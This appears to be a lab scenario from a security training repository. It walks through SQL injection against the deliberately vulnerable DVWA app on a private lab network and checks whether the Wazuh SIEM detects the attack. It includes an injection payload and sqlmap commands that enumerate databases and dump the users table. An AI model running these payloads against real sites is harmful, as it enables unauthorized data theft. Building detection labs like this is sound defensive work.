# Scenario 02: SQL Injection against DVWA

**MITRE ATT&CK technique:** T1190 — Exploit Public-Facing Application
**Target:** DVWA (Damn Vulnerable Web App), security level: low
**Difficulty:** beginner/intermediate

## Setup

```bash
cd scenarios/02-dvwa-sqli
vagrant up
ansible-playbook -i inventory.ini ../../ansible/wazuh-agent.yml \
  -e wazuh_manager_ip=192.168.56.5
```

Visit `http://192.168.56.21` in Kali's browser, log in
(`admin` / `password` — DVWA's documented default), set security level to
**low** under DVWA Security, then go to the SQL Injection module.

## Attack walkthrough (from Kali)

1. **Manual confirmation** — in the SQLi input field, try:
   ```
   1' OR '1'='1
   ```
   If the page returns all user records instead of one, the injection
   point is confirmed.

2. **Automate extraction with sqlmap**, pointing at the vulnerable
   parameter (grab your session cookie from the browser first):
   ```bash
   sqlmap -u "http://192.168.56.21/vulnerabilities/sqli/?id=1&Submit=Submit#" \
     --cookie="PHPSESSID=<your_session_id>; security=low" \
     --dbs
   ```

3. **Dump a table** once you've identified the database:
   ```bash
   sqlmap -u "http://192.168.56.21/vulnerabilities/sqli/?id=1&Submit=Submit#" \
     --cookie="PHPSESSID=<your_session_id>; security=low" \
     -D dvwa -T users --dump
   ```

## What Wazuh should show

- DVWA's Apache access logs need to be added as a log source
  (`/var/log/apache2/access.log`) in `ossec.conf` on the target — add
  this via the `wazuh-agent.yml` playbook's `localfile` block, or
  manually for now.
- Wazuh's built-in web attack rules (`web,attack,` group, e.g. rule
  **31103** family for SQL injection signatures in access logs) should
  fire when sqlmap's payloads hit the access log.
- If nothing fires: this usually means the access log isn't being
  shipped yet, not that the attack failed — check `ossec.conf` on the
  target first. This is a common and useful early lesson in log source
  coverage gaps.

## Cleanup

```bash
vagrant destroy -f
```
